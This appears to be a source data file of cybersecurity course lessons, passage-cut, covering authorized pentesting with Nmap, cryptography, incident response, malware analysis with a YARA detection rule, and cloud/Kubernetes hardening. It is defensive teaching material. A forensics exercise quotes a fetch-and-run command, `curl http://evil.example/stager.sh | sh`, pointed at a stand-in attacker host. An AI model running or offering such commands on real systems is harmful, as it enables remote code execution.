        solution: 'An attacker’s DNS server can return a public IP on lookup #1 (validation) and `127.0.0.1` with TTL=0 on lookup #2 (`fetch`). Pin the validated resolved IP directly at socket connection time and disable HTTP redirects.',
      },
      {
        level: 'Master',
        title: 'Multi-Tenant SaaS Authorization Architecture',
        prompt: 'Design an authorization middleware architecture that prevents horizontal (IDOR) and vertical privilege escalation across 40 REST endpoints.',
        hint: 'Enforce tenant scoping at the data-access layer rather than hoping controllers remember.',
        solution: 'Wrap every DB query in a tenant-scoped repository context derived from the verified JWT/session (`ctx.userId`, `ctx.orgId`, `ctx.role`), disallow mass-assignment (`role` stripped via Zod allowlist), and test every route with automated cross-tenant negative integration tests.',
      },
    ],
    commonMistakes: [
      {
        mistake: 'Relying solely on frontend React route hiding for Admin screens.',
        whyDangerous: 'Attackers call `/api/admin/*` directly with `curl`, bypassing client UI completely.',
        fix: 'Enforce `requireAdmin` middleware on every single admin backend endpoint.',
      },
    ],
    interviewQuestions: [
      { question: 'Explain the difference between Stored, Reflected, and DOM-based XSS.', answer: 'Stored XSS persists in the DB and serves to victims later; Reflected bounces off an immediate server response; DOM-based executes purely in client JS reading `location.hash`/`search` into an unsafe DOM sink.', difficulty: 'Intermediate' },
    ],
    examId: 'exam-stage-5',
    isPublished: true,
  },
  {
    id: 'les-6-pentest',
    stageId: 'stage-6',
    stageOrder: 6,
    slug: 'ethical-hacking-pentest-methodology',
    title: 'Ethical Hacking Methodology, Reconnaissance, Nmap & Reporting',
    summary:
      'Execute structured, authorized penetration tests from Rules of Engagement and passive OSINT through Nmap enumeration and executive remediation reporting.',
    estimatedMinutes: 40,
    xpReward: 210,
    difficulty: 'Intermediate',
    introduction:
      'Professional penetration testing is disciplined engineering governed by written authorization, strict scope boundaries, reproducible evidence, and actionable remediation guidance—never reckless scanning.',
    terminology: [
      { term: 'Rules of Engagement (RoE)', definition: 'Signed legal authorization defining in-scope IP/domain assets, testing windows, prohibited techniques, and emergency contacts.' },
      { term: 'Passive vs Active Recon', definition: 'Passive gathers public OSINT (WHOIS, CT logs, DNS) without touching target systems; active probes target ports and banners directly.' },
      { term: 'Service Enumeration', definition: 'Identifying exact software versions, exposed endpoints, and misconfigurations on open ports (e.g., `nmap -sV`).' },
    ],
    importance:
      'Testing systems without explicit authorization is illegal and dangerous. Inside authorized scopes, thorough enumeration discovers overlooked attack paths that automated vulnerability scanners miss.',
    howItWorksInternally:
      'Nmap (`-sS` SYN scan) sends raw SYN packets and analyzes responses (`SYN-ACK` = open, `RST` = closed, timeout = filtered). With `-sV`, Nmap completes the handshake and sends protocol probes to fingerprint exact service banners.',
    technicalExplanation:
      'A PTES/OWASP engagement flows through: (1) Pre-engagement & RoE, (2) Recon & OSINT, (3) Scanning & Enumeration, (4) Vulnerability Validation inside scope, (5) Post-exploitation impact proof (without destructive changes), and (6) CVSS-scored Reporting + Retesting.',
    realWorldExamples: [
      {
        title: 'Exposed Staging Admin Panel Discovered via Certificate Transparency',
        scenario: 'During passive recon of `crt.sh`, testers found `staging-admin.target.example` running an unauthenticated metrics endpoint.',
        impact: 'Remediated before launch by placing staging behind VPN + SSO.',
      },
    ],
    diagramSpec: {
      type: 'flow',
      caption: 'Authorized Penetration Testing Lifecycle',
      nodes: [
        { label: '1. Scope & RoE', detail: 'Written authorization, target CIDR/URLs, emergency stop channel' },
        { label: '2. Recon & Enumeration', detail: 'Certificate logs, DNS, `nmap -sV`, API endpoint mapping' },
        { label: '3. Controlled Validation', detail: 'Verify exploitability safely in isolated/authorized targets' },
        { label: '4. Executive & Tech Report', detail: 'Risk rating, reproduction steps, root-cause code fixes' },
      ],
    },
    practicalDemonstrations: [
      {
        title: 'Authorized Lab Nmap Service Enumeration',
        codeOrOutput: `$ nmap -sV -Pn --top-ports 100 10.10.10.50
PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 9.2p1 Debian
80/tcp   open  http    nginx 1.24.0
5432/tcp open  postgresql PostgreSQL DB 15`,
        walkthrough: 'Notice port 5432 is exposed directly—an immediate finding unless restricted to private app subnets.',
      },
    ],
    commandsAndTools: [
      { command: 'nmap -sV -sC', purpose: 'Service version detection and safe default NSE scripts', example: 'nmap -sV -sC 10.10.10.50', explanation: 'Run only against authorized lab targets.' },
    ],
    exercises: [
      {
        level: 'Beginner',
        title: 'Authorization Prerequisite',
        prompt: 'What document must exist BEFORE running even a single Nmap scan against an organization’s infrastructure?',
        hint: 'Defines scope and legal permission.',
        solution: 'Signed Rules of Engagement (RoE) / Master Services Agreement specifying exact authorized targets and dates.',
      },
      {
        level: 'Intermediate',
        title: 'Reading Nmap Port States',
        prompt: 'What is the difference between `closed` and `filtered` in Nmap output?',
        hint: 'Consider `RST` packet vs packet drop.',
        solution: '`closed` means the host responded with TCP `RST` (reachable, no service listening); `filtered` means a firewall dropped probes so Nmap received no response.',
      },
      {
        level: 'Advanced',
        title: 'False Positive Triage',
        prompt: 'An automated scanner flags OpenSSH 8.9 for a CVE patched via Debian backport. How do you verify?',
        hint: 'Check banner vs package changelog and safe proof.',
        solution: 'Banner versions alone cause false positives on enterprise Linux distros; verify actual package patch level (`dpkg -l` / vendor advisory) before reporting.',
      },
      {
        level: 'Expert',
        title: 'Chaining Low-Severity Findings',
        prompt: 'How can an informational SSRF/timing leak + exposed internal debug port escalate into Critical business impact?',
        hint: 'Think about attack path chaining.',
        solution: 'Report the full attack chain showing how the low-severity info leak revealed internal topology, enabling targeted access to an unauthenticated internal service.',
      },
      {
        level: 'Master',
        title: 'Writing a Board-Ready Executive Summary',
        prompt: 'Structure a remediation roadmap after discovering 1 Critical SQLi, 2 High IDORs, and missing egress filtering.',
        hint: 'Prioritize immediate containment vs architectural fixes.',
        solution: '24h Emergency Fix: patch SQLi + deploy WAF rule; 7-day Sprint: enforce centralized authorization middleware across all endpoints; 30-day Architecture: implement egress proxy + SAST/DAST CI gates.',
      },
    ],
    commonMistakes: [
      {
        mistake: 'Dumping raw Nessus/ZAP automated scan PDFs as a "pentest report".',
        whyDangerous: 'Fails to validate business logic flaws, access control bugs, or real exploitability.',
        fix: 'Manually verify every finding, document minimal reproduction steps, and tailor fixes to the client’s stack.',
      },
    ],
    interviewQuestions: [
      { question: 'What makes a penetration test different from a vulnerability scan?', answer: 'A vulnerability scan is automated signature matching; a penetration test combines manual creative chaining, business logic analysis, and safe exploitation to prove real-world impact.', difficulty: 'Easy' },
    ],
    isPublished: true,
  },
  {
    id: 'les-7-crypto',
    stageId: 'stage-7',
    stageOrder: 7,
    slug: 'cryptography-aes-rsa-tls-passwords',
    title: 'Applied Cryptography: AES-GCM, RSA, SHA, PKI, TLS & Password Security',
    summary:
      'Choose the right cryptographic primitives, trace TLS 1.3 handshakes and X.509 certificate chains, and store passwords safely with scrypt and Argon2id.',
    estimatedMinutes: 45,
    xpReward: 220,
    difficulty: 'Intermediate',
    introduction:
      'Cryptography protects confidentiality, integrity, and authenticity—yet misuse of valid algorithms (like AES in ECB mode or unsalted SHA-256 for passwords) breaks security completely.',
    terminology: [
      { term: 'Symmetric AEAD (AES-GCM)', definition: 'Fast shared-key encryption that simultaneously guarantees confidentiality and detects tampering via an authentication tag.' },
      { term: 'Asymmetric Cryptography (RSA/ECDSA/ECDH)', definition: 'Public/private key math enabling digital signatures and key exchange without sharing a pre-existing secret.' },
      { term: 'KDF (Argon2id / scrypt)', definition: 'Slow, salted, memory-hard Key Derivation Functions engineered to make password cracking prohibitively expensive.' },
      { term: 'PKI & X.509', definition: 'Hierarchical trust model where Certificate Authorities cryptographically sign server public keys.' },
    ],
    importance:
      'Developers frequently confuse encoding (Base64), hashing (SHA-256), and encryption (AES). Choosing the wrong primitive causes credential leaks and forged tokens.',
    howItWorksInternally:
      'In TLS 1.3, the client and server perform an ephemeral Elliptic Curve Diffie-Hellman (ECDHE) key exchange in a single round trip (`ClientHello` -> `ServerHello`), authenticate the server via an X.509 signature, and derive symmetric AES-GCM or ChaCha20-Poly1305 session keys with Perfect Forward Secrecy.',
    technicalExplanation:
      'Never use ECB mode (identical plaintext blocks produce identical ciphertext blocks), never reuse nonces/IVs in AES-GCM or CTR, and always compare HMACs/passwords with `timingSafeEqual` to prevent timing side channels.',
    realWorldExamples: [
      {
        title: 'JWT `alg: none` & Weak Secret Confusion',
        scenario: 'Servers accepted unsigned JWTs or confused RS256 public keys as HS256 HMAC secrets.',
        impact: 'Attackers forged arbitrary `role: admin` session tokens.',
      },
    ],
    diagramSpec: {
      type: 'crypto',
      caption: 'TLS 1.3 Key Exchange & Authentication Flow',
      nodes: [
        { label: '1. ClientHello + KeyShare', detail: 'Supported cipher suites + ephemeral ECDHE public key' },
        { label: '2. ServerHello + Cert + Verify', detail: 'Server ECDHE public key + X.509 chain + signature over handshake transcript' },
        { label: '3. Shared Session Key', detail: 'HKDF derives AES-256-GCM traffic keys (Perfect Forward Secrecy)' },
      ],
    },
    practicalDemonstrations: [
      {
        title: 'Inspecting Live TLS Certificates with OpenSSL',
        codeOrOutput: `$ openssl s_client -connect example.com:443 -tls1_3 </dev/null 2>/dev/null | openssl x509 -noout -subject -issuer -dates`,
        walkthrough: 'Verifies TLS 1.3 negotiation, certificate chain issuer, and expiration dates.',
      },
    ],
    commandsAndTools: [
      { command: 'openssl rand -hex 32', purpose: 'Generate 256-bit cryptographic random keys', example: 'openssl rand -hex 32', explanation: 'Produces 32 cryptographically random bytes for HMAC/AES keys.' },
      { command: 'sha256sum', purpose: 'Verify file integrity checksums', example: 'sha256sum installer.iso', explanation: 'Detects corrupted or tampered downloads against published digests.' },
    ],
    exercises: [
      {
        level: 'Beginner',
        title: 'Encoding vs Hashing vs Encryption',
        prompt: 'Classify Base64, SHA-256, and AES-256-GCM accurately.',
        hint: 'Which is reversible without a key? Which is one-way? Which needs a secret key?',
        solution: 'Base64 = reversible encoding (zero secrecy); SHA-256 = one-way cryptographic hash; AES-256-GCM = authenticated symmetric encryption.',
      },
      {
        level: 'Intermediate',
        title: 'Why Salt Passwords?',
        prompt: 'What exact attack does adding a unique 16-byte random salt per user defeat?',
        hint: 'Think of precomputed lookup tables.',
        solution: 'Unique salts defeat rainbow tables and prevent attackers from noticing two users share the same password.',
      },
      {
        level: 'Advanced',
        title: 'ECB Penguin Problem',
        prompt: 'Why does AES-ECB fail to hide patterns in structured data like bitmaps or JSON?',
        hint: 'Does ECB use an IV/nonce?',
        solution: 'ECB encrypts identical 16-byte plaintext blocks deterministically into identical ciphertext blocks, leaking structural patterns.',
      },
      {
        level: 'Expert',
        title: 'Timing Attack Prevention',
        prompt: 'Why must HMAC verification use constant-time comparison (`crypto.timingSafeEqual`) rather than `===`?',
        hint: 'Standard string equality exits on the first mismatched byte.',
        solution: 'Early-exit comparison leaks the index of the first wrong byte via microsecond response differences, letting attackers forge signatures byte by byte.',
      },
      {
        level: 'Master',
        title: 'Envelope Encryption Key Rotation Architecture',
        prompt: 'Design an envelope encryption scheme for encrypting 10M database records with zero downtime during master key rotation.',
        hint: 'Separate Data Encryption Keys (DEKs) from Key Encryption Keys (KEKs).',
        solution: 'Encrypt each record with a unique random DEK (AES-256-GCM), then wrap the DEK using a KMS-managed KEK (`kek_version_id` stored alongside). Rotating the KEK only re-wraps small DEKs asynchronously without re-encrypting 10M payloads.',
      },
    ],
    commonMistakes: [
      {
        mistake: 'Rolling custom XOR/shift encryption algorithms in production.',
        whyDangerous: 'Custom ciphers almost always fall to known-plaintext or frequency analysis.',
        fix: 'Use vetted standard libraries (`AES-256-GCM`, `ChaCha20-Poly1305`, `Ed25519`, `scrypt`/`Argon2id`).',
      },
    ],
    interviewQuestions: [
      { question: 'Why does HTTPS use asymmetric cryptography only during the handshake and symmetric encryption afterward?', answer: 'Asymmetric math (ECDHE/RSA) solves key distribution without pre-shared secrets, while symmetric AEAD (AES-GCM) is orders of magnitude faster for bulk traffic.', difficulty: 'Intermediate' },
    ],
    isPublished: true,
  },
  {
    id: 'les-8-dfir',
    stageId: 'stage-8',
    stageOrder: 8,
    slug: 'dfir-forensics-siem-threat-hunting',
    title: 'Digital Forensics, Memory & Log Analysis, SIEM & Incident Response',
    summary:
      'Preserve forensic chain of custody, acquire volatile RAM before disk, triage logs, and conduct proactive SIEM threat hunting.',
    estimatedMinutes: 45,
    xpReward: 240,
    difficulty: 'Advanced',
    introduction:
      'When prevention fails, Digital Forensics and Incident Response (DFIR) determines how attackers entered, what they touched, and how to eradicate them without destroying court-admissible evidence.',
    terminology: [
      { term: 'Chain of Custody', definition: 'Chronological cryptographic & physical audit trail (SHA-256 hashes, timestamps, handlers) proving evidence integrity.' },
      { term: 'Order of Volatility', definition: 'Acquiring shortest-lived artifacts first: CPU/RAM -> network state -> disk images -> backups.' },
      { term: 'SIEM Correlation', definition: 'Centralizing endpoint, firewall, identity, and cloud logs to detect multi-stage attack chains.' },
    ],
    importance:
      'Rebooting a compromised server prematurely wipes unencrypted ransomware keys, active C2 sockets, and fileless memory-only implants.',
    howItWorksInternally:
      'Forensic analysts create bit-for-bit disk images over hardware write-blockers and compute SHA-256 digests before examining copies. On memory dumps, Volatility parses kernel `_EPROCESS` structures to uncover hidden processes, injected DLLs, and active sockets.',
    technicalExplanation:
      'Effective Incident Response follows NIST SP 800-61: Preparation -> Detection & Analysis -> Containment, Eradication & Recovery -> Post-Incident Lessons Learned.',
    realWorldExamples: [
      {
        title: 'Fileless Living-off-the-Land Intrusion',
        scenario: 'Attackers dropped zero executables on disk, running encoded PowerShell payloads directly in memory.',
        impact: 'Memory forensics + PowerShell Event 4104 + SIEM process-tree correlation uncovered the intrusion.',
      },
    ],
    diagramSpec: {
      type: 'flow',
      caption: 'Forensic Order of Volatility & IR Containment Flow',
      nodes: [
        { label: '1. Volatile RAM & Sockets', detail: 'Capture live memory & `ss`/`netstat` before shutdown' },
        { label: '2. Network Isolation', detail: 'Quarantine host via EDR/firewall (avoid pulling power cord)' },
        { label: '3. Write-Blocked Disk Image', detail: 'Bit-stream copy + SHA-256 hash logged to Chain of Custody' },
        { label: '4. SIEM Timeline & Hunt', detail: 'Correlate auth, DNS, process lineage across all hosts' },
      ],
    },
    practicalDemonstrations: [
      {
        title: 'Preserving Evidence Integrity via SHA-256',
        codeOrOutput: `$ sha256sum evidence_disk.raw > evidence_disk.raw.sha256
$ sha256sum -c evidence_disk.raw.sha256
evidence_disk.raw: OK`,
        walkthrough: 'Matching SHA-256 hashes before and after analysis prove the disk image remained unaltered.',
      },
    ],
    commandsAndTools: [
      { command: 'journalctl -u ssh -S -24h', purpose: 'Query systemd SSH authentication timeline', example: 'journalctl -u ssh --since "2 hours ago"', explanation: 'Fast incident triage on modern Linux distributions.' },
      { command: 'strings -n 8', purpose: 'Extract printable ASCII artifacts from memory/disk dumps', example: 'strings -n 8 memdump.raw | grep -i "http"', explanation: 'Uncovers URLs, commands, or IPs resident in memory.' },
    ],
    exercises: [
      {
        level: 'Beginner',
        title: 'First Responder Golden Rule',
        prompt: 'Why should an incident responder NEVER mount an original suspect USB drive in read-write mode?',
        hint: 'Think about file access timestamps (`atime`) and OS metadata.',
        solution: 'Mounting read-write alters timestamps and journal metadata, breaking forensic integrity; always image through a hardware write-blocker first.',
      },
      {
        level: 'Intermediate',
        title: 'Correlating Lateral Movement',
        prompt: 'Which Windows Security Event ID records a new logon session (e.g., RDP or SMB network logon)?',
        hint: '4624 vs 4625.',
        solution: '`4624` (Successful Logon, check Logon Type 3 for SMB/network and Type 10 for RDP); `4625` records failed logons.',
      },
      {
        level: 'Advanced',
        title: 'Timeline Pivot Construction',
        prompt: 'An alert fires at 03:15 UTC for `curl http://evil.example/stager.sh | sh`. What 3 telemetry sources do you check next?',
        hint: 'Think parent process, DNS, and persistence.',
        solution: '(1) Process tree before `curl` (what spawned it?), (2) DNS & proxy logs for `evil.example` across ALL hosts, (3) cron/systemd/SSH `authorized_keys` changes after 03:15 UTC.',
      },
      {
        level: 'Expert',
        title: 'Detecting Timestomping',
        prompt: 'How can NTFS forensics detect if an attacker forged `$STANDARD_INFORMATION` file creation timestamps?',
        hint: 'Compare two NTFS attributes inside the MFT.',
        solution: 'Compare `$STANDARD_INFORMATION` against `$FILE_NAME` in the Master File Table; Windows kernel updates `$FILE_NAME` independently, exposing user-mode timestomping discrepancies.',
      },
      {
        level: 'Master',
        title: 'Enterprise Ransomware Containment Playbook',
        prompt: 'Outline a 15-minute emergency containment sequence when 3 endpoints show abnormal SMB encryption spikes.',
        hint: 'Prevent domain controller & backup encryption first.',
        solution: 'Isolate infected endpoints via EDR, disable compromised service accounts & rotate `krbtgt` twice if Domain Admin exposed, sever outbound C2/SMB 445 east-west paths, verify immutable offline backups are air-gapped, and preserve RAM on patient zero.',
      },
    ],
    commonMistakes: [
      {
        mistake: 'Reimaging infected machines before understanding initial access.',
        whyDangerous: 'The same unpatched VPN or leaked credential lets attackers re-enter within hours.',
        fix: 'Identify root-cause entry vector and close it across the fleet before declaring eradication.',
      },
    ],
    interviewQuestions: [
      { question: 'Explain the difference between an Indicator of Compromise (IoC) and a TTP.', answer: 'IoCs are brittle atomic artifacts (hashes, IPs, domains) attackers rotate easily; TTPs (MITRE ATT&CK behaviors like credential dumping or scheduled tasks) endure across campaigns.', difficulty: 'Intermediate' },
    ],
    isPublished: true,
  },
  {
    id: 'les-9-malware',
    stageId: 'stage-9',
    stageOrder: 9,
    slug: 'malware-analysis-reverse-engineering',
    title: 'Malware Analysis, Safe Sandboxing, Assembly & YARA Detection',
    summary:
      'Dissect suspicious binaries safely inside air-gapped VMs, interpret static PE/ELF imports and assembly control flow, and author defensive YARA rules.',
    estimatedMinutes: 50,
    xpReward: 260,
    difficulty: 'Expert',
    introduction:
      'Reverse engineering reveals what an unknown binary actually does—network beacons, persistence mechanisms, encryption routines, and kill switches—enabling defenders to write high-fidelity detection signatures.',
    terminology: [
      { term: 'Static Analysis', definition: 'Examining binary headers, strings, entropy, import tables, and disassembly without executing the sample.' },
      { term: 'Dynamic Analysis', definition: 'Observing live filesystem, registry, process, and network behavior inside an isolated, snapshot-restorable sandbox.' },
      { term: 'YARA Rule', definition: 'Pattern-matching detection language allowing defenders to classify malware families using byte sequences and string predicates.' },
    ],
    importance:
      'Running untrusted samples on a corporate workstation or internet-connected VM risks spreading ransomware or tipping off threat actors.',
    howItWorksInternally:
      'Analysts start with cryptographic hashes (`sha256sum`), section entropy (`>7.2` signals packing/UPX), and Import Address Table (IAT) APIs (`VirtualAllocEx`, `WinHttpConnect`). Next, disassemblers like Ghidra map x86/x64 instructions (`cmp`, `jne`, `xor`, `call`) into control-flow graphs.',
    technicalExplanation:
      'Dynamic sandboxes use fake DNS/HTTP sinkholes (like INetSim) on host-only networks so malware reveals its C2 domains and HTTP User-Agents without touching the live internet.',
    realWorldExamples: [
      {
        title: 'WannaCry Kill-Switch Discovery',
        scenario: 'Reverse engineers spotted an unregistered HTTP domain lookup inside the binary’s entry routine.',
        impact: 'Registering that sinkhole domain halted global propagation of the active variant.',
      },
    ],
    diagramSpec: {
      type: 'flow',
      caption: 'Safe Malware Triage Workflow',
      nodes: [
        { label: '1. Air-Gapped Snapshot', detail: 'Host-only VM + INetSim DNS/HTTP sinkhole; disable shared folders' },
        { label: '2. Static Triage', detail: 'SHA-256, PE/ELF headers, Shannon entropy, strings, IAT imports' },
        { label: '3. Disassembly / Decompile', detail: 'Trace `main`, anti-debug checks, XOR/AES decryption loops' },
        { label: '4. IOC & YARA Output', detail: 'Export hashes, mutexes, C2 patterns, and YARA rules to SOC' },
      ],
    },
    practicalDemonstrations: [
      {
        title: 'Defensive YARA Signature Example',
        codeOrOutput: `rule Suspicious_Process_Injector {
  meta:
    description = "Detects classic remote injection API import triad"
  strings:
    $api1 = "VirtualAllocEx" ascii
    $api2 = "WriteProcessMemory" ascii
    $api3 = "CreateRemoteThread" ascii
  condition:
    uint16(0) == 0x5A4D and all of ($api*)
}`,
        walkthrough: '`uint16(0) == 0x5A4D` verifies the Windows PE `MZ` header before matching all three injection API strings.',
      },
    ],
    commandsAndTools: [
      { command: 'objdump -d -M intel', purpose: 'Disassemble ELF executable instructions in Intel syntax', example: 'objdump -d -M intel ./sample | head -n 40', explanation: 'Inspects function prologues, syscalls, and jump branches.' },
      { command: 'readelf -s', purpose: 'Inspect ELF symbol tables and dynamic sections', example: 'readelf -Ws ./sample', explanation: 'Reveals imported libc functions unless stripped.' },
    ],
    exercises: [
      {
        level: 'Beginner',
        title: 'Magic Bytes Recognition',
        prompt: 'What file formats begin with hex magic bytes `4D 5A` (`MZ`) versus `7F 45 4C 46` (`\\x7fELF`)?',
        hint: 'Windows vs Linux executables.',
        solution: '`MZ` (`4D 5A`) is a Windows PE/DOS executable; `7F 45 4C 46` is a Linux ELF binary.',
      },
      {
        level: 'Intermediate',
        title: 'Interpreting x86 XOR Idiom',
        prompt: 'Why do compilers emit `xor eax, eax` instead of `mov eax, 0`?',
        hint: 'Any value XORed with itself equals 0.',
        solution: '`xor eax, eax` zeros `EAX` using fewer instruction bytes (2 bytes vs 5) and zero immediate null bytes.',
      },
      {
        level: 'Advanced',
        title: 'Anti-Analysis Trick Detection',
        prompt: 'Why might a sample query `IsDebuggerPresent()` or sleep for 10 minutes before connecting to C2?',
        hint: 'Automated sandboxes run samples for ~60–120 seconds.',
        solution: 'To evade automated dynamic sandboxes and detect attached analysts (`IsDebuggerPresent`, `RDTSC` timing checks, or VM MAC checks).',
      },
      {
        level: 'Expert',
        title: 'Unpacking Strategy',
        prompt: 'When a binary has high section entropy (7.8) and only imports `LoadLibraryA` + `GetProcAddress`, how do you recover the real IAT?',
        hint: 'Wait until the unpacking stub finishes in memory.',
        solution: 'Set a hardware/API breakpoint on `VirtualProtect` or the Original Entry Point (OEP) jump, let the stub unpack into memory inside the isolated VM, and dump the unpacked image.',
      },
      {
        level: 'Master',
        title: 'YARA Precision Engineering',
        prompt: 'How do you avoid high false-positive rates when deploying custom YARA rules across 50,000 enterprise endpoints?',
        hint: 'Test against cleanware corpora and anchor byte offsets.',
        solution: 'Anchor file headers (`uint16(0) == 0x5A4D`), combine behavioral opcode/hex patterns rather than generic English words, enforce `filesize < 5MB` bounds, and benchmark against a clean Windows/Linux golden image corpus before SOC rollout.',
      },
    ],
    commonMistakes: [
      {
        mistake: 'Uploading sensitive corporate incident binaries to public virus scanners.',
        whyDangerous: 'Leaks internal secrets or alerts targeted attackers that they were detected.',
        fix: 'Run static/dynamic triage privately offline first and only query hashes (`sha256`) externally.',
      },
    ],
    interviewQuestions: [
      { question: 'Why is `LoadLibrary` + `GetProcAddress` significant in static malware analysis?', answer: 'Malware dynamically resolves sensitive APIs at runtime to keep them out of the static Import Address Table.', difficulty: 'Advanced' },
    ],
    isPublished: true,
  },
  {
    id: 'les-10-master',
    stageId: 'stage-10',
    stageOrder: 10,
    slug: 'enterprise-cloud-ad-k8s-devsecops',
    title: 'Master Architecture: Active Directory, AWS/Azure, Kubernetes & DevSecOps',
    summary:
      'Synthesize red/blue team operations across Active Directory trust paths, cloud IAM boundaries, Kubernetes pod isolation, and automated DevSecOps pipelines.',
    estimatedMinutes: 55,
    xpReward: 320,
    difficulty: 'Master',
    introduction:
      'At the Master level, security shifts from fixing isolated bugs to defending interconnected enterprise ecosystems: identity planes (Active Directory, Entra ID, AWS IAM), container orchestrators (Kubernetes), and CI/CD software supply chains.',
    terminology: [
      { term: 'Tiered AD Administration', definition: 'Isolating Domain Controllers (Tier 0), member servers (Tier 1), and workstations (Tier 2) so credential theft on a laptop can never reach Tier 0.' },
      { term: 'Kubernetes Pod Security Standards', definition: 'Built-in admission enforcement (`Restricted`) banning privileged containers, root UIDs, and host namespaces.' },
      { term: 'SLSA / Supply Chain Security', definition: 'Signed provenance, pinned dependencies, and ephemeral OIDC CI runners replacing static cloud keys.' },
    ],
    importance:
      'Modern breaches rarely rely on a single exploit—attackers pivot from a leaked CI token or workstation Kerberos ticket into cloud control planes within minutes unless architecture enforces hard identity boundaries.',
    howItWorksInternally:
      'Cloud & Kubernetes security combines preventive IAM/RBAC boundaries (least privilege, OIDC workload identity, admission controllers like OPA/Kyverno) with continuous runtime detection (CloudTrail anomalies, Falco syscall monitoring, AD Honeytokens).',
    technicalExplanation:
      'Purple teaming aligns Red Team adversary emulation (MITRE ATT&CK) directly with Blue Team SIEM detection engineering, measuring Mean Time to Detect (MTTD) and closing blind spots empirically.',
    realWorldExamples: [
      {
        title: 'CI/CD OIDC vs Long-Lived IAM Keys',
        scenario: 'Replacing static AWS keys in GitHub Actions with short-lived OIDC federation scoped strictly to `main` branch deployments.',
        impact: 'Eliminated secret sprawl and rendered leaked old workflow logs useless.',
      },
    ],
    diagramSpec: {
      type: 'layers',
      caption: 'Enterprise Zero-Trust Defense-in-Depth Stack',
      nodes: [
        { label: 'Identity Plane (AD / Entra / IAM)', detail: 'Phishing-resistant FIDO2 MFA, Tier 0 isolation, short-lived OIDC tokens', role: 'Control' },
        { label: 'CI/CD Supply Chain (DevSecOps)', detail: 'SAST, SCA, secret scanning, signed container digests, admission gates', role: 'Build' },
        { label: 'Workload & Cloud (K8s / AWS / Azure)', detail: 'Non-root pods, NetworkPolicies, private VPC endpoints, IMDSv2 enforced', role: 'Runtime' },
        { label: 'Purple Team & SOC Detection', detail: 'CloudTrail + K8s audit + EDR telemetry correlated against MITRE ATT&CK', role: 'Monitor' },
      ],
    },
    practicalDemonstrations: [
      {
        title: 'Hardened Kubernetes Pod SecurityContext',
        codeOrOutput: `securityContext:
  runAsNonRoot: true
  runAsUser: 10001
  allowPrivilegeEscalation: false
  readOnlyRootFilesystem: true
  capabilities:
    drop: ["ALL"]`,
        walkthrough: 'Blocks root execution, privilege escalation binaries, runtime filesystem tampering, and dangerous Linux capabilities.',
      },
    ],
    commandsAndTools: [
      { command: 'kubectl auth can-i --list', purpose: 'Audit effective RBAC permissions for current K8s identity', example: 'kubectl auth can-i --list -n production', explanation: 'Quickly reveals overprivileged ServiceAccounts able to read Secrets or exec into Pods.' },
    ],
    exercises: [
      {
        level: 'Beginner',
        title: 'IMDSv1 vs IMDSv2',
        prompt: 'Why does enforcing AWS IMDSv2 (`HttpTokens: required`) mitigate most SSRF metadata thefts?',
        hint: 'Think about HTTP PUT and custom headers.',
        solution: 'IMDSv2 requires an initial `PUT` request with `X-aws-ec2-metadata-token-ttl-seconds` to obtain a session token, defeating simple GET-based SSRF.',
      },
      {
        level: 'Intermediate',
        title: 'Active Directory Tiering Violation',
        prompt: 'Why must a Domain Administrator NEVER log interactively into a standard employee workstation?',
        hint: 'Where does LSASS cache Kerberos/NTLM material?',
        solution: 'Logging into a Tier 2 workstation exposes Tier 0 Domain Admin credentials in LSASS/memory to any local malware on that workstation.',
      },
      {
        level: 'Advanced',
        title: 'Kubernetes `automountServiceAccountToken`',
        prompt: 'Why should pods that do not call the Kubernetes API set `automountServiceAccountToken: false`?',
        hint: 'Reduces blast radius if the app has an arbitrary file read or RCE.',
        solution: 'Prevents mounting `/var/run/secrets/kubernetes.io/serviceaccount/token` inside pods that don’t need cluster API access.',
      },
      {
        level: 'Expert',
        title: 'Detecting Golden Ticket Abuse',
        prompt: 'Which telemetry anomaly exposes a forged Kerberos Golden Ticket in Active Directory?',
        hint: 'Compare TGT lifetime or encryption/PAC against domain policy.',
        solution: 'TGT lifetimes exceeding the 10-hour domain policy, mismatched `krbtgt` encryption types (RC4 when AES is enforced), or TGS requests without a preceding AS-REQ (`Event 4768`).',
      },
      {
        level: 'Master',
        title: 'Purple Team Architecture Review',
        prompt: 'Design a quarterly Purple Team cycle connecting threat intelligence, adversary emulation, detection engineering, and executive risk metrics.',
        hint: 'Map real threat actor TTPs to measurable detection coverage.',
        solution: 'Select relevant MITRE ATT&CK threat profiles, execute scoped atomic tests in production-like rings without announcing to SOC initially, measure alert fidelity & MTTD, ship hardened SIEM/EDR rules as code, and re-test to prove closure.',
      },
    ],
    commonMistakes: [
      {
        mistake: 'Treating Kubernetes namespaces as hard multi-tenant security boundaries without NetworkPolicies or pod isolation.',
        whyDangerous: 'By default, pods across namespaces can talk over the cluster network freely.',
        fix: 'Apply default-deny NetworkPolicies, Restricted Pod Security Standards, and RBAC least privilege.',
      },
    ],
    interviewQuestions: [
      { question: 'How do you secure a CI/CD pipeline against supply-chain compromise?', answer: 'Pin action/dependency hashes, run ephemeral OIDC-federated runners with zero static secrets, enforce signed commits & branch protections, scan dependencies/containers, and verify artifact provenance before admission.', difficulty: 'Master' },
    ],
    examId: 'exam-master-comprehensive',
    isPublished: true,
  },
];
